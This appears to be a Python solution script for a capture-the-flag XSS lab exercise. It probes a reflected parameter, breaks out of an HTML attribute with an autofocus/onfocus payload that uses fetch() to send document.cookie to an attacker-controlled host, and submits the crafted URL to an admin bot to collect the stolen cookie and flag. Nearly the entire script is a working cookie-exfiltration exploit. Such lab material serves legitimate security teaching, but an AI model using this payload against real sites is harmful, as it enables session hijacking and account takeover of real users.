"""10 XSS: identify the injection CONTEXT, then pick a payload that fits it.
Here input lands inside an HTML attribute; < and > are encoded, quotes are not."""
from urllib.parse import quote
import requests
from common import BASE, ATTACKER, step, show, admin_bot, wait_for_log, reset_attacker, find_flag, done

reset_attacker()
URL = f"{BASE}/xss/profile"

step("Probe with a unique marker plus every special character")
probe = 'zq1<>"\'`'
html = requests.get(URL, params={"nick": probe}).text
show("reflection", html[html.find("zq1") - 25: html.find("zq1") + 40])
step('Context = inside value="..."; < > encoded; " survives -> break out of the attribute')

payload = (f'" autofocus onfocus="fetch(\'{ATTACKER}/collect?c=\'+'
           f'encodeURIComponent(document.cookie))" x="')
show("payload", payload)
victim_url = f"{URL}?nick={quote(payload)}"
html = requests.get(victim_url).text
show("rendered", html[html.find("<input"):html.find("</form>")])

step("Report the URL to the admin bot")
show("bot", admin_bot("10", victim_url))
hit = wait_for_log(lambda e: "c" in e["args"])
show("exfil", hit)
done(find_flag(str(hit)))
